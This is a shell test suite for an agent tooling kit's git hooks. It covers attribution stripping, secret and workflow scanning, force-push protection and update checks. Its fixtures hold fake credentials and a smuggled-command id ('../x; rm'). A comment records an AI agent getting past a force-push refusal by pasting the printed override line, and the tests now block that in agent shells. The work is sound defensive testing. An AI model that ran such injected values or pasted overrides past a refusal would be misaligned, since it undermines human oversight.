#!/bin/sh
# the-agent-kit test suite - exercises all four hooks in throwaway repos, the command-guard corpus,
# and the installer's doctor (check).
# set -u plus explicit setup guards: a failed mktemp / git init aborts (exit 2) rather than printing
# misleading PASS lines on empty output. Exits non-zero if any assertion fails.
set -u
# The installer styles its output for a person at a terminal, and these two would switch that on or off.
unset AGENT_KIT_UI NO_COLOR AGENT_KIT_BANNER
KIT=$(CDPATH= cd -- "$(dirname -- "$0")/.." && pwd)
fail=0
pass() { printf 'PASS: %s\n' "$1"; }
bad()  { printf 'FAIL: %s\n' "$1"; fail=1; }
has()  { printf '%s\n' "$2" | grep -qi -- "$1"; }
# The kit's AGENTS.md carries the kit REPO's own PROJECT-CONFIG block, so a fixture that needs the
# shipped template (empty block) must be built the way a fresh install builds it, not by copying the
# file. Before 2026-09-26 these fixtures used `cp` plus a sed on the placeholder sentence; once the
# block was filled the sed silently became a no-op and two tests went green without testing anything.
# Built by a REAL fresh install into a throwaway repo, then copied out: that tests the artifact the
# installer actually ships. (Sourcing install.sh as a library does not work inside a subshell - its
# library-mode guard falls through to `exit`, which ends the subshell before anything is written.)
kit_rules() {  # $1 = target path
  t=$(mktemp -d) || return 1
  ( cd "$t" && git init -q && sh "$KIT/install.sh" project >/dev/null 2>&1 )
  cp "$t/AGENTS.md" "$1"; rm -rf "$t"
}

# ---------- command-guard (tool layer) ----------
echo "== command-guard (tool layer) =="
PY=""; for p in python3 python "py -3"; do [ "$(printf 'print(1)' | $p - 2>/dev/null)" = "1" ] && { PY="$p"; break; }; done
if [ -n "$PY" ]; then
  $PY "$KIT/test/command_guard_cases.py" "$KIT/hooks/command-guard.py" || bad "command-guard corpus"
  $PY "$KIT/test/progress_cases.py" "$KIT/hooks/progress.py" || bad "progress-update hook cases"
  $PY "$KIT/test/machine_cases.py" || bad "machine install-record cases"
  $PY "$KIT/test/project_cases.py" || bad "project install-record cases"
  $PY "$KIT/test/shipped_history.py" || bad "an entry the kit once shipped is unknown to machine.py"
  $PY "$KIT/test/mcp_wrap_cases.py" || bad "mcp-wrap cases"
  $PY "$KIT/test/mcp_orphans_cases.py" || bad "mcp-orphans corpus"
  $PY "$KIT/test/tidy_procs_cases.py" || bad "tidy-procs corpus"
  $PY "$KIT/test/tidy_scan_cases.py" || bad "tidy-scan cases"
  $PY "$KIT/test/adherence_harness_cases.py" || bad "adherence harness cases (summary, speed panel)"
  $PY "$KIT/test/compaction_cases.py" || bad "compaction harness cases (stream parser, scorer)"
  $PY "$KIT/test/compact_restore_cases.py" || bad "compaction restore hook cases"
  $PY "$KIT/test/env_repair_cases.py" || bad "shell set-up repair hook cases"
  $PY "$KIT/test/dispatch_check_cases.py" || bad "subagent dispatch check hook cases"
  $PY "$KIT/test/turn_end_cases.py" || bad "turn-end leftovers check cases"
else
  bad "no working python found - command-guard NOT tested (install Python 3)"
fi

# ---------- commit-msg (attribution) ----------
echo "== commit-msg (attribution) =="
w=$(mktemp -d) || exit 2; cd "$w" || exit 2
git init -q -b main || exit 2; git config user.email t@e.com; git config user.name T
# Pin the hooks dir: a machine with the kit's own install has a GLOBAL core.hooksPath, and
# without this the throwaway repo runs the INSTALLED hook, not the one under test - so a change to
# hooks/ passes or fails on someone's machine state (found 2026-09-21, when a new strip rule "failed").
git config core.hooksPath .git/hooks
cp "$KIT/hooks/commit-msg" .git/hooks/commit-msg; chmod +x .git/hooks/commit-msg
cat > m1 <<'EOF'
feat: add widget

Implements the widget per the plan.

Claude-Session: https://claude.ai/code/session_ABC123
Co-authored-by: Jane Dev <jane@example.com>
🤖 Generated with [Claude Code](https://claude.com/claude-code)

Co-Authored-By: Claude <noreply@anthropic.com>
EOF
git commit -q --allow-empty -F m1 || bad "C1 setup commit failed"
b=$(git log -1 --format=%B)
has 'Co-Authored-By: Claude' "$b" && bad "C1 Claude co-author NOT stripped" || pass "C1 Claude co-author stripped"
has 'Generated with'        "$b" && bad "C1 Generated-with NOT stripped"    || pass "C1 Generated-with stripped"
has 'session_ABC123'        "$b" && bad  "C1 Claude-Session NOT stripped"   || pass "C1 Claude-Session trailer stripped"
has 'Jane Dev'              "$b" && pass "C1 human co-author preserved"     || bad  "C1 human co-author LOST"
has 'Implements the widget' "$b" && pass "C1 body preserved"               || bad  "C1 body LOST"
printf 'test: fixture\n\nThis fixture was generated with Claude for testing and must stay.\n' > m2
git commit -q --allow-empty -F m2 || bad "C2 setup"; b=$(git log -1 --format=%B)
has 'generated with Claude for testing' "$b" && pass "C2 prose preserved" || bad "C2 prose WRONGLY stripped"
printf 'fix: patch\n\nCo-authored-by: Codex <noreply@openai.com>\n' > m3
git commit -q --allow-empty -F m3 || bad "C3 setup"; b=$(git log -1 --format=%B)
has 'codex' "$b" && bad "C3 Codex co-author NOT stripped" || pass "C3 Codex co-author stripped"
printf 'chore: clean message\n' > m4
git commit -q --allow-empty -F m4 || bad "C4 setup"; b=$(git log -1 --format=%B)
has 'chore: clean message' "$b" && pass "C4 clean message kept" || bad "C4 clean message altered -> [$b]"
printf 'feat: x\n\nCo-authored-by: Claude Martinez <claude.martinez@realco.com>\nCo-authored-by: Devin Smith <devin@realco.com>\n' > m5
git commit -q --allow-empty -F m5 || bad "C5 setup"; b=$(git log -1 --format=%B)
has 'Claude Martinez' "$b" && pass "C5 human 'Claude' preserved" || bad "C5 human 'Claude' STRIPPED"
has 'Devin Smith'     "$b" && pass "C5 human 'Devin' preserved"  || bad "C5 human 'Devin' STRIPPED"
# C7: a bare agent session URL on its own line goes; prose that merely mentions a session stays
printf 'fix: session timeout\n\nThe session cookie expired early; see Claude-Session handling in auth.\n\nhttps://claude.ai/code/session_XYZ789\n' > m7
git commit -q --allow-empty -F m7 || bad "C7 setup"; b=$(git log -1 --format=%B)
has 'session_XYZ789' "$b" && bad "C7 bare session URL NOT stripped" || pass "C7 bare session URL stripped"
has 'session cookie expired early' "$b" && pass "C7 prose mentioning a session preserved" || bad "C7 prose WRONGLY stripped"
# C6 (reversed): an all-attribution message must be BLOCKED (fail-closed)
printf '\xf0\x9f\xa4\x96 Generated with [Claude Code](https://claude.com/claude-code)\n\nCo-Authored-By: Claude <noreply@anthropic.com>\n' > m6
if git commit -q --allow-empty -F m6 2>/dev/null; then bad "C6 all-attribution commit was ALLOWED"; else pass "C6 all-attribution commit BLOCKED (fail-closed)"; fi
cd "$KIT"; rm -rf "$w"

# ---------- pre-commit (secret scan) ----------
echo "== pre-commit (secret scan) =="
w=$(mktemp -d) || exit 2; cd "$w" || exit 2
git init -q -b main || exit 2; git config user.email t@e.com; git config user.name T
# Pin the hooks dir: a machine with the kit's own install has a GLOBAL core.hooksPath, and
# without this the throwaway repo runs the INSTALLED hook, not the one under test - so a change to
# hooks/ passes or fails on someone's machine state (found 2026-09-21, when a new strip rule "failed").
git config core.hooksPath .git/hooks
cp "$KIT/hooks/pre-commit" .git/hooks/pre-commit; chmod +x .git/hooks/pre-commit
printf 'ok\n' > clean.txt; git add clean.txt
if git commit -q -m clean 2>/dev/null; then pass "PC clean commit passes"; else bad "PC clean blocked"; fi
sec() { printf '%s\n' "$2" > "$1"; git add "$1"
  if git commit -q -m x 2>/dev/null; then bad "PC $3 committed"; else pass "PC $3 blocked"; fi
  git reset -q >/dev/null 2>&1; rm -f "$1"; }
# These fixtures are SPLIT deliberately. pre-commit scans every staged line, so a literal fake key
# here would make the kit's own repo un-committable by its own hook - with `--no-verify`, which the
# kit denies, as the only way out. Adjacent quoted strings concatenate in sh, so `sec` still receives
# the intact secret and writes it to disk for the scanner to catch. Keep them split.
sec s1 "AKIA""IOSFODNN7EXAMPLE"             'AWS key'
sec s2 "sk-""abcdefghijklmnopqrstuvwx12345" 'sk- key'
sec s3 "-----BEGIN RSA PRIVATE"" KEY-----"  'private key'
# PC-G: with gitleaks installed, a clean commit still passes and its finding still blocks, on the
# current CLI (`gitleaks git`, 8.19+) and on an older one that has only `protect`. A fake on PATH
# lists FAKE_SUB in its help and exits FAKE_RC when that subcommand runs.
fg=$(mktemp -d) || exit 2
printf '#!/bin/sh\ncase "$1" in\n--help|help) printf "Available Commands:\\n  %%s  scan\\n" "$FAKE_SUB" ;;\n"$FAKE_SUB") exit "${FAKE_RC:-0}" ;;\n*) echo "unknown command" >&2; exit 1 ;;\nesac\n' > "$fg/gitleaks"
chmod +x "$fg/gitleaks"
for sub in git protect; do
  printf 'ok %s\n' "$sub" > g.txt; git add g.txt
  if PATH="$fg:$PATH" FAKE_SUB=$sub FAKE_RC=0 git commit -q -m g 2>/dev/null; then pass "PC-G clean commit passes with gitleaks ($sub)"
  else bad "PC-G clean commit BLOCKED with gitleaks ($sub)"; git reset -q >/dev/null 2>&1; fi
  printf 'leak %s\n' "$sub" > g.txt; git add g.txt
  if PATH="$fg:$PATH" FAKE_SUB=$sub FAKE_RC=1 git commit -q -m g 2>/dev/null; then bad "PC-G gitleaks ($sub) finding committed"
  else pass "PC-G gitleaks ($sub) finding blocks"; git reset -q >/dev/null 2>&1; fi
done
rm -rf "$fg"; git rm -q --cached g.txt >/dev/null 2>&1; rm -f g.txt
# PC-A: GitHub Actions pinned to a floating ref are blocked; SHA, local, digest and exempt pass; and an
# UNCHANGED floating line never blocks a commit that only touches another line.
mkdir -p .github/workflows
S40=0123456789abcdef0123456789abcdef01234567
D64=0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef
wfc() { printf 'jobs:\n  x:\n    steps:\n%s\n' "$1" > .github/workflows/ci.yml; git add .github/workflows/ci.yml
  if git commit -q -m wf 2>/dev/null; then r=0; else r=1; git reset -q >/dev/null 2>&1; fi; return $r; }
wfc "      - uses: actions/checkout@v4"                      && bad "PC-A1 floating tag committed"      || pass "PC-A1 floating tag blocked"
wfc "      - uses: github/super-linter@main"                 && bad "PC-A2 floating branch committed"   || pass "PC-A2 floating branch blocked"
wfc "      - uses: actions/checkout@$S40  # v4"              && pass "PC-A3 SHA-pinned action passes"   || bad "PC-A3 SHA-pinned action BLOCKED"
wfc "      - uses: ./.github/actions/build"                   && pass "PC-A4 local action passes"        || bad "PC-A4 local action BLOCKED"
wfc "      - uses: docker://alpine@sha256:$D64"               && pass "PC-A5 digest-pinned image passes" || bad "PC-A5 digest-pinned image BLOCKED"
wfc "      - uses: docker://alpine:3.20"                      && bad "PC-A6 floating image committed"    || pass "PC-A6 floating image blocked"
wfc "      - uses: acme/internal@main  # pin-exempt: our own repo" && pass "PC-A7 pin-exempt line passes" || bad "PC-A7 pin-exempt line BLOCKED"
# PC-A8: an existing floating step is left alone when an unrelated line changes
printf 'jobs:\n  x:\n    steps:\n      - uses: old/thing@v1  # pin-exempt: seeding\n' > .github/workflows/ci.yml
git add .github/workflows/ci.yml; git commit -q -m seed 2>/dev/null
sed 's/  # pin-exempt: seeding//' .github/workflows/ci.yml > c2 && mv c2 .github/workflows/ci.yml
mv .git/hooks/pre-commit .git/hooks/pre-commit.off   # an old repo's state, committed before the kit existed
git commit -qam 'seed an unpinned step, as an old repo would have' >/dev/null 2>&1
mv .git/hooks/pre-commit.off .git/hooks/pre-commit
printf '      - uses: actions/checkout@%s  # v4\n' "$S40" >> .github/workflows/ci.yml; git add .github/workflows/ci.yml
if git commit -q -m touch 2>/dev/null; then pass "PC-A8 an untouched old floating step does not block"; else bad "PC-A8 an untouched old floating step BLOCKED an unrelated commit"; git reset -q; fi
# PC-B: a pipeline that cannot fail is not a gate. A newly added `continue-on-error: true` is blocked (the
# adherence eval's case 29 failed 0/3 with the rules present, in every measurement); false, a comment and a
# line that says why (`# gate-exempt: <reason>`) pass; an untouched old line never blocks.
git rm -q -f --cached .github/workflows/ci.yml 2>/dev/null; rm -f .github/workflows/ci.yml
wfy() { printf '%s\n' "$1" > .github/workflows/gate.yml; git add .github/workflows/gate.yml
  if git commit -q -m wf 2>/dev/null; then r=0; else r=1; git reset -q >/dev/null 2>&1; fi; return $r; }
wfy "$(printf 'jobs:\n  scan:\n    steps:\n      - name: Security scan\n        run: ./scan.sh\n        continue-on-error: true')" \
  && bad "PC-B1 a step-level continue-on-error: true was committed" || pass "PC-B1 step-level continue-on-error: true blocked"
wfy "$(printf 'jobs:\n  scan:\n    continue-on-error: true\n    steps:\n      - run: ./scan.sh')" \
  && bad "PC-B2 a job-level continue-on-error: true was committed" || pass "PC-B2 job-level continue-on-error: true blocked"
wfy "$(printf 'jobs:\n  scan:\n    steps:\n      - run: ./scan.sh\n        continue-on-error: false')" \
  && pass "PC-B3 continue-on-error: false passes" || bad "PC-B3 continue-on-error: false BLOCKED"
wfy "$(printf 'jobs:\n  scan:\n    steps:\n      - run: ./scan.sh\n        continue-on-error: true  # gate-exempt: the nightly canary may fail')" \
  && pass "PC-B4 a gate-exempt line passes" || bad "PC-B4 a gate-exempt line BLOCKED"
wfy "$(printf 'jobs:\n  scan:\n    steps:\n      - run: ./scan.sh\n        # continue-on-error: true')" \
  && pass "PC-B5 a commented continue-on-error passes" || bad "PC-B5 a commented continue-on-error BLOCKED"
wfy "$(printf 'jobs:\n  scan:\n    strategy: { fail-fast: false, continue-on-error: true }\n    steps:\n      - run: ./scan.sh')" \
  && bad "PC-B7 flow-style continue-on-error: true was committed" || pass "PC-B7 flow-style continue-on-error: true blocked"
wfy "$(printf 'jobs:\n  scan:\n    steps:\n      - run: ./scan.sh\n        "continue-on-error": True')" \
  && bad "PC-B8 a quoted key with True was committed" || pass "PC-B8 a quoted key with True blocked"
mkdir -p .github/actions/lint
printf 'runs:\n  using: composite\n  steps:\n    - run: ./lint.sh\n      shell: bash\n      continue-on-error: true\n' > .github/actions/lint/action.yml
git add .github/actions/lint/action.yml
if git commit -q -m act 2>/dev/null; then bad "PC-B9 a composite action step that cannot fail was committed"; git reset -q; else pass "PC-B9 a composite action's continue-on-error: true blocked"; fi
rm -rf .github/actions
printf 'jobs:\n  scan:\n    steps:\n      - run: ./scan.sh\n        continue-on-error: true\n' > .github/workflows/gate.yml
mv .git/hooks/pre-commit .git/hooks/pre-commit.off
git add .github/workflows/gate.yml; git commit -qm 'an old repo, committed before the kit' >/dev/null 2>&1
mv .git/hooks/pre-commit.off .git/hooks/pre-commit
printf '      - run: echo more\n' >> .github/workflows/gate.yml; git add .github/workflows/gate.yml
if git commit -q -m touch 2>/dev/null; then pass "PC-B6 an untouched old continue-on-error does not block"; else bad "PC-B6 an untouched old continue-on-error BLOCKED an unrelated commit"; git reset -q; fi
# PC-M: unresolved merge conflict markers. A file whose added lines hold both a `<<<<<<<` and a `>>>>>>>`
# line is blocked; a lone `=======` (a setext underline), markers inside a Markdown code fence and an
# exempt fixture pass; an old file that already held markers never blocks an unrelated commit. The markers
# are built at run time so this file never holds one at column one, the same reason the secrets are split.
L=$(printf '%s' '<<<<<<<'); R=$(printf '%s' '>>>>>>>'); E='======='
cmk() { printf '%s\n' "$2" > "$1"; git add -- "$1"
  if git commit -q -m cm 2>.git/cm.err; then r=0; else r=1; git reset -q >/dev/null 2>&1; fi; return $r; }
cmk src.c "$(printf '%s HEAD\nint a;\n%s\nint b;\n%s feature' "$L" "$E" "$R")" \
  && bad "PC-M1 a source file with conflict markers was committed" || pass "PC-M1 a source file with conflict markers blocked"
has 'src.c' "$(cat .git/cm.err)" && has 'conflict' "$(cat .git/cm.err)" \
  && pass "PC-M1 the message names the file" || bad "PC-M1 the message does not name the file"
cmk setext.md "$(printf 'Title\n%s\n\nText.' "$E")" \
  && pass "PC-M2 a lone ======= line passes" || bad "PC-M2 a lone ======= line BLOCKED"
cmk fence.md "$(printf 'A merge looks like this:\n\n```\n%s HEAD\nours\n%s\ntheirs\n%s topic\n```' "$L" "$E" "$R")" \
  && pass "PC-M3 markers inside a Markdown code fence pass" || bad "PC-M3 markers inside a Markdown code fence BLOCKED"
cmk open.md "$(printf '# Notes\n\n%s HEAD\nours\n%s\ntheirs\n%s topic' "$L" "$E" "$R")" \
  && bad "PC-M4 Markdown with markers outside a fence was committed" || pass "PC-M4 Markdown with markers outside a fence blocked"
cmk fixture.c "$(printf '// conflict-marker-exempt: merge test fixture\n%s HEAD\n%s\n%s topic' "$L" "$E" "$R")" \
  && pass "PC-M5 an exempt fixture passes" || bad "PC-M5 an exempt fixture BLOCKED"
cmk 'my notes.txt' "$(printf '%s HEAD\nours\n%s\ntheirs\n%s topic' "$L" "$E" "$R")" \
  && bad "PC-M6 a file name with a space and markers was committed" || pass "PC-M6 a file name with a space and markers blocked"
has 'my notes.txt' "$(cat .git/cm.err)" && pass "PC-M6 the message names the file with a space" || bad "PC-M6 the message does not name the file with a space"
printf '%s HEAD\nold\n%s\n%s topic\n' "$L" "$E" "$R" > old.c
mv .git/hooks/pre-commit .git/hooks/pre-commit.off
git add old.c; git commit -qm 'an old repo, committed with markers' >/dev/null 2>&1
mv .git/hooks/pre-commit.off .git/hooks/pre-commit
printf 'more\n' >> clean.txt; git add clean.txt
if git commit -q -m touch 2>/dev/null; then pass "PC-M7 an untouched old file with markers does not block"; else bad "PC-M7 an untouched old file with markers BLOCKED an unrelated commit"; git reset -q; fi
cd "$KIT"; rm -rf "$w"

# ---------- pre-push (force / delete / non-ff to a protected branch) ----------
echo "== pre-push (force / delete / non-ff) =="
w=$(mktemp -d) || exit 2; cd "$w" || exit 2
git init -q -b main || exit 2; git config user.email t@e.com; git config user.name T
# Pin the hooks dir: a machine with the kit's own install has a GLOBAL core.hooksPath, and
# without this the throwaway repo runs the INSTALLED hook, not the one under test - so a change to
# hooks/ passes or fails on someone's machine state (found 2026-09-21, when a new strip rule "failed").
git config core.hooksPath .git/hooks
printf '1\n' > f; git add f; git commit -q -m c1; s1=$(git rev-parse HEAD)
printf '2\n' >> f; git add f; git commit -q -m c2; s2=$(git rev-parse HEAD)
z=0000000000000000000000000000000000000000
pp() { printf '%s\n' "$1" | sh "$KIT/hooks/pre-push" 2>/dev/null; }
pp "refs/heads/main $s2 refs/heads/main $s1" && pass "PP fast-forward allowed"   || bad "PP ff blocked"
pp "refs/heads/main $s1 refs/heads/main $s2" && bad "PP force/non-ff allowed"    || pass "PP force/non-ff blocked"
pp "x $z refs/heads/main $s2"                && bad "PP delete allowed"          || pass "PP delete blocked"
pp "refs/heads/feat $s1 refs/heads/feat $s2" && pass "PP feature-branch allowed" || bad "PP feature blocked"
# PP5: CREATING a branch sends an all-zero remote sha. That must be allowed, or the release flow
# (which creates `main` from an orphan commit the first time) cannot push at all. Untested until
# 2026-09-26, when it became load-bearing.
pp "refs/heads/main $s2 refs/heads/main $z"   && pass "PP new-branch push allowed"  || bad "PP new-branch push BLOCKED"
# PP6-PP10: a release-only branch marked in the PUSHED commit's AGENTS.md. Every push to it is refused -
# a plain fast-forward and a creation included - unless AGENT_KIT_RELEASE=1; other branches and tags pass.
printf '# rules
<!-- PROJECT-CONFIG:START -->
<!-- agent-kit: release-branch=main -->
<!-- PROJECT-CONFIG:END -->
' > AGENTS.md
git add AGENTS.md; git commit -q -m c3; s3=$(git rev-parse HEAD)
pp "refs/heads/main $s3 refs/heads/main $s2"     && bad "PP6 plain push to a release-only branch ALLOWED" || pass "PP6 plain push to a release-only branch refused"
pp "refs/heads/main $s3 refs/heads/main $z"      && bad "PP7 creating a release-only branch ALLOWED"      || pass "PP7 creating a release-only branch refused"
( printf '%s
' "refs/heads/main $s3 refs/heads/main $s2" | AGENT_KIT_RELEASE=1 sh "$KIT/hooks/pre-push" 2>/dev/null )                                                  && pass "PP8 release push with AGENT_KIT_RELEASE=1 allowed" || bad "PP8 release push with the flag BLOCKED"
pp "refs/heads/develop $s3 refs/heads/develop $s2" && pass "PP9 the work branch is unaffected"            || bad "PP9 the work branch BLOCKED"
pp "refs/tags/v1.0.0 $s3 refs/tags/v1.0.0 $z"    && pass "PP10 a release tag is never refused"            || bad "PP10 a release tag BLOCKED"
# PP11: a push cannot exempt itself by deleting the marker - the branch's current tip still carries it.
git checkout -q -b nomark; printf '# rules\n' > AGENTS.md; git commit -q -am c4; s4=$(git rev-parse HEAD)
pp "refs/heads/main $s4 refs/heads/main $s3"     && bad "PP11 a push that removes the marker ALLOWED"    || pass "PP11 a push that removes the marker is still refused"
# PP12-PP13: AGENT_KIT_ALLOW_FORCE is for a person at their own terminal. In an agent's shell (Claude Code,
# Codex, Antigravity each mark it) the override is refused: run with --dangerously-skip-permissions, nothing
# else stops an agent pasting the line the refusal prints (seen live on Antigravity, 2026-10-21).
ppf() { printf '%s\n' "refs/heads/feat $s1 refs/heads/main $s2" \
  | env -u CLAUDE_CODE_CHILD_SESSION -u CODEX_THREAD_ID -u ANTIGRAVITY_CONVERSATION_ID AGENT_KIT_ALLOW_FORCE=1 "$@" sh "$KIT/hooks/pre-push" 2>/dev/null; }
ppf && pass "PP12 force push with AGENT_KIT_ALLOW_FORCE=1 from a person's shell allowed" || bad "PP12 the override was refused outside an agent"
agents_refused=1
for m in CLAUDE_CODE_CHILD_SESSION=1 CODEX_THREAD_ID=t1 ANTIGRAVITY_CONVERSATION_ID=c1; do ppf "$m" && agents_refused=0; done
[ "$agents_refused" = 1 ] && pass "PP13 the force override is refused in a Claude Code, Codex or Antigravity shell" \
  || bad "PP13 an agent's shell could use AGENT_KIT_ALLOW_FORCE"
cd "$KIT"; rm -rf "$w"

# ---------- kit-check.py (session-start update check) ----------
# Silent when everything is current; one line per actionable item; never updates anything; exits 0 on
# every path. A local bare repo stands in for GitHub through AGENT_KIT_REPO, so nothing here needs a
# network, and a fake HOME stands in for the machine-wide share.
echo "== kit-check.py (session-start update check) =="
if [ -n "$PY" ]; then
  k=$(mktemp -d) || exit 2
  git init -q -b main "$k/src" && ( cd "$k/src" && git -c user.email=t@e.com -c user.name=T commit -q --allow-empty -m r1 )
  latest=$(git -C "$k/src" rev-parse HEAD)
  mkdir -p "$k/home/.the-agent-kit"
  printf '# rules v2\n<!-- PROJECT-CONFIG:START -->\n<!-- PROJECT-CONFIG:END -->\n' > "$k/home/.the-agent-kit/AGENTS.md"
  git init -q "$k/proj"
  # Python on Windows reads USERPROFILE and native paths, so /tmp-style paths from this shell must be
  # converted, or the check would silently look in the wrong place and every test would pass empty.
  wp() { cygpath -m "$1" 2>/dev/null || printf '%s' "$1"; }
  KH=$(wp "$k/home"); KS=$(wp "$k/src"); KN=$(wp "$k/nowhere")
  kc() {  # $1 = cwd for the session -> stdout of the check
    printf '{"cwd":"%s","source":"startup"}' "$(wp "$1")" | HOME="$KH" USERPROFILE="$KH" AGENT_KIT_REPO="$KS" $PY "$KIT/hooks/kit-check.py" 2>/dev/null
  }
  printf '%s\n' "$(printf '%s' "$latest" | cut -c1-7)" > "$k/home/.the-agent-kit/.kit-version"
  o=$(kc "$k/proj"); [ -z "$o" ] && pass "K1 current kit, no rules file: silent" || bad "K1 spoke when current: $o"
  rm -f "$k/home/.the-agent-kit/.update-check"; printf 'abc1234\n' > "$k/home/.the-agent-kit/.kit-version"
  o=$(kc "$k/proj"); has 'install.sh update' "$o" && pass "K2 behind: one line naming install.sh update" || bad "K2 did not report a newer release"
  o=$(HOME="$KH" USERPROFILE="$KH" AGENT_KIT_REPO="$KN" $PY "$KIT/hooks/kit-check.py" </dev/null 2>/dev/null)
  has 'install.sh update' "$o" && pass "K3 same-day answer comes from the cache, no network" || bad "K3 cache not used"
  rm -f "$k/home/.the-agent-kit/.update-check"
  o=$(printf '{}' | HOME="$KH" USERPROFILE="$KH" AGENT_KIT_REPO="$KN" $PY "$KIT/hooks/kit-check.py" 2>/dev/null); rc=$?
  [ -z "$o" ] && [ "$rc" = 0 ] && pass "K4 unreachable repo: silent, exit 0" || bad "K4 unreachable repo not silent (rc=$rc): $o"
  o=$(printf '{}' | AGENT_KIT_NO_UPDATE_CHECK=1 HOME="$KH" USERPROFILE="$KH" AGENT_KIT_REPO="$KS" $PY "$KIT/hooks/kit-check.py" 2>/dev/null)
  [ -z "$o" ] && pass "K5 AGENT_KIT_NO_UPDATE_CHECK=1: silent" || bad "K5 opt-out ignored"
  printf '%s\n' "$(printf '%s' "$latest" | cut -c1-7)" > "$k/home/.the-agent-kit/.kit-version"
  printf '# rules v1 (old)\n<!-- PROJECT-CONFIG:START -->\nmine\n<!-- PROJECT-CONFIG:END -->\n' > "$k/proj/AGENTS.md"
  o=$(kc "$k/proj"); has 'run here: ~/.the-agent-kit/install.sh ' "$o" && pass "K6 project rules differ: one line naming install.sh, to run in the project" || bad "K6 stale project rules not reported"
  printf '# rules v2\n<!-- PROJECT-CONFIG:START -->\nmine\n<!-- PROJECT-CONFIG:END -->\n' > "$k/proj/AGENTS.md"
  o=$(kc "$k/proj"); [ -z "$o" ] && pass "K7 project rules current (own block differs): silent" || bad "K7 spoke about a current project: $o"
  printf '<!-- The universal rules live in your global files -->\n<!-- PROJECT-CONFIG:START -->\n<!-- PROJECT-CONFIG:END -->\n' > "$k/proj/AGENTS.md"
  o=$(kc "$k/proj"); [ -z "$o" ] && pass "K8 --lean stub: silent" || bad "K8 nagged an extension stub"
  o=$(kc "$KIT"); has 'differ from your installed kit' "$o" && bad "K9 told the kit's own repo to overwrite its rules" || pass "K9 the kit's own repo is never told to overwrite its rules"
  # K10-K17: recommended tools. Only what is missing from the user's copy of recommended.json, for the
  # tool that started the session; web items only in a web project; a recommended one at most weekly, an optional one once; silent when
  # it cannot tell (an unreadable config is not "missing").
  cp "$KIT/hooks/recommended.json" "$k/home/.the-agent-kit/recommended.json"
  # A stand-in gitleaks on PATH, so whether this machine has the real one never changes a result.
  mkdir -p "$k/bin"; : > "$k/bin/gitleaks"; : > "$k/bin/gitleaks.exe"; chmod +x "$k/bin/gitleaks"
  KOPT='"superpowers":"2026-01-01","ponytail":"2026-01-01","headroom":"2026-01-01","you-should-know":"2026-01-01"'
  kt() {  # $1 = tool, $2 = cwd -> stdout; the record of what was offered is reset unless $3 = keep.
    # KE stands in for Claude Code's entry point, so a suite run from a headless session tests the same thing.
    # By default the optional tools count as already offered, so each case sees only the recommended ones; fresh = nothing offered yet.
    case "${3:-}" in keep) ;; fresh) rm -f "$k/home/.the-agent-kit/.tools-check" ;;
      *) printf '{"asked":{"claude":{%s},"codex":{%s}}}' "$KOPT" "$KOPT" > "$k/home/.the-agent-kit/.tools-check" ;; esac
    printf '{"cwd":"%s","source":"startup"}' "$(wp "$2")" | CLAUDE_CODE_ENTRYPOINT="${KE:-cli}" PATH="$k/bin:$PATH" HOME="$KH" USERPROFILE="$KH" AGENT_KIT_REPO="$KS" $PY "$KIT/hooks/kit-check.py" --tool "$1" 2>/dev/null
  }
  rm -f "$k/proj/AGENTS.md"
  o=$(kt claude "$k/proj"); has 'Context7' "$o" && ! has 'Playwright' "$o" \
    && pass "K10 missing core tool named; web tools not suggested outside a web project" || bad "K10 wrong suggestions: $o"
  printf '# rules v2\n<!-- PROJECT-CONFIG:START -->\n**Platform / intent:** web - production\n<!-- PROJECT-CONFIG:END -->\n' > "$k/proj/AGENTS.md"
  o=$(kt claude "$k/proj"); has 'Playwright' "$o" && has 'Impeccable' "$o" && has 'claude mcp add' "$o" \
    && pass "K11 web project: web tools suggested with their install command" || bad "K11 web tools not suggested: $o"
  printf '{"mcpServers":{"context7":{},"playwright":{},"chrome-devtools":{}}}' > "$k/home/.claude.json"
  for s in impeccable frontend-design playwright-cli; do mkdir -p "$k/home/.claude/skills/$s"; : > "$k/home/.claude/skills/$s/SKILL.md"; done
  o=$(kt claude "$k/proj"); [ -z "$o" ] && pass "K12 everything installed: silent" || bad "K12 spoke with everything installed: $o"
  printf '{"mcpServers":{"playwright":{},"chrome-devtools":{}}}' > "$k/home/.claude.json"
  o1=$(kt claude "$k/proj"); o2=$(kt claude "$k/proj" keep)
  has 'Context7' "$o1" && [ -z "$o2" ] && pass "K13 an offer made today is not repeated in the next session" || bad "K13 throttle broken: [$o1] then [$o2]"
  # K13b: a recommended tool is offered again a week after it was last offered, and not before.
  aged() { $PY -c "import json,sys,time; d=time.strftime('%Y-%m-%d',time.localtime(time.time()-int(sys.argv[2])*86400)); json.dump({'asked':{'claude':{i:d for i in ('context7','superpowers','ponytail','headroom','you-should-know')}}},open(sys.argv[1],'w'))" "$(wp "$k/home/.the-agent-kit/.tools-check")" "$1"; }
  aged 3; o1=$(kt claude "$k/proj" keep); aged 8; o2=$(kt claude "$k/proj" keep)
  [ -z "$o1" ] && has 'Context7' "$o2" && pass "K13b a recommended tool is offered again after a week, not after three days" || bad "K13b weekly cadence wrong: [$o1] then [$o2]"
  # K13c: a headless Claude Code run has nobody to answer: silent, and the offer is not spent.
  o1=$(KE=sdk-cli kt claude "$k/proj"); o2=$(kt claude "$k/proj" keep)
  [ -z "$o1" ] && has 'Context7' "$o2" && pass "K13c a headless run is not asked, and the next interactive session still is" || bad "K13c headless handling wrong: [$o1] then [$o2]"
  # K13d: what the user declines is recorded with --dismiss and is never offered again; a bad id changes nothing.
  kd() { HOME="$KH" USERPROFILE="$KH" $PY "$KIT/hooks/kit-check.py" --dismiss "$@" 2>&1; }
  cp "$k/home/.the-agent-kit/recommended.json" "$k/reco.keep"
  o=$(kd context7); rc=$?; o2=$(kt claude "$k/proj"); o3=$(kd '../x; rm'); rc3=$?
  [ "$rc" = 0 ] && has 'context7' "$o" && [ -z "$o2" ] && [ "$rc3" = 1 ] \
    && [ "$($PY -c "import json,sys; print(json.load(open(sys.argv[1]))['dismissed'])" "$(wp "$k/home/.the-agent-kit/recommended.json")")" = "['context7']" ] \
    && pass "K13d --dismiss records a declined tool, it is not offered again, and a bad id is refused" || bad "K13d dismiss wrong: [$o] rc=$rc [$o2] [$o3] rc3=$rc3"
  cp "$k/reco.keep" "$k/home/.the-agent-kit/recommended.json"
  printf 'not json' > "$k/home/.claude.json"
  o=$(kt claude "$k/proj"); has 'Context7' "$o" && bad "K14 unreadable config reported as missing" || pass "K14 unreadable config: no false reminder"
